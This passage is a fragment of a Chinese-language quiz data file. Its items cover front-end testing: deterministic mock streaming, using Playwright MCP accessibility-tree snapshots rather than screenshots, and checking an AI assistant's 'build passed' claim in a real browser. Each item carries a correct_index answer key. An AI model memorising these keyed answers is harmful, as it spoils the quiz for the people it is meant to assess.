                        "因为真实大模型在测试环境里不支持返回中文",
                    ],
                    "correct_index": 0,
                    "explanation": "前端回归测的是界面流式渲染、中断按钮和卡片状态机靠不靠谱，确定性的假吐字演习才能让自动化防线快又稳。",
                },
                {
                    "question": "Playwright MCP 巡检网页时，为什么优先拿“无障碍树快照（门牌号清单）”给 AI 看，而不是每次都拍整屏高清大图？",
                    "options": [
                        "因为 Playwright 根本没做截图功能",
                        "因为无障碍树可以自动绕过登录校验",
                        "因为高清大图不能保存在电脑里",
                        "无障碍树是纯文本结构化目录，省额度、抗微小排版变动，还能顺便暴露出按钮没起名字的无障碍缺陷",
                    ],
                    "correct_index": 3,
                    "explanation": "照着角色和人话标签名找按钮，既精准又省算力，还会自然逼着你写出无障碍友好的干净 HTML。",
                },
                {
                    "question": "当 AI 助手刚改完一版复杂界面，兴冲冲汇报“代码构建全绿，可以上线了”时，你最应该立刻补发哪一句？",
                    "options": [
                        "太棒了，直接合并上线吧",
                        "先别合并！用 Playwright 或 Playwright MCP 在真浏览器走一遍主流程，确认手机窄屏无溢出且控制台零红字报错",
                        "换成另一种语言把这些界面再重写一遍",
                        "给每段代码多补十行中文注释就好",
                    ],
                    "correct_index": 1,
                    "explanation": "静态构建通过离真正能用还差十万八千里，只有真浏览器走完主流程且红灯清零才算闭环交付。",
                },
            ],
        },
    ],
}
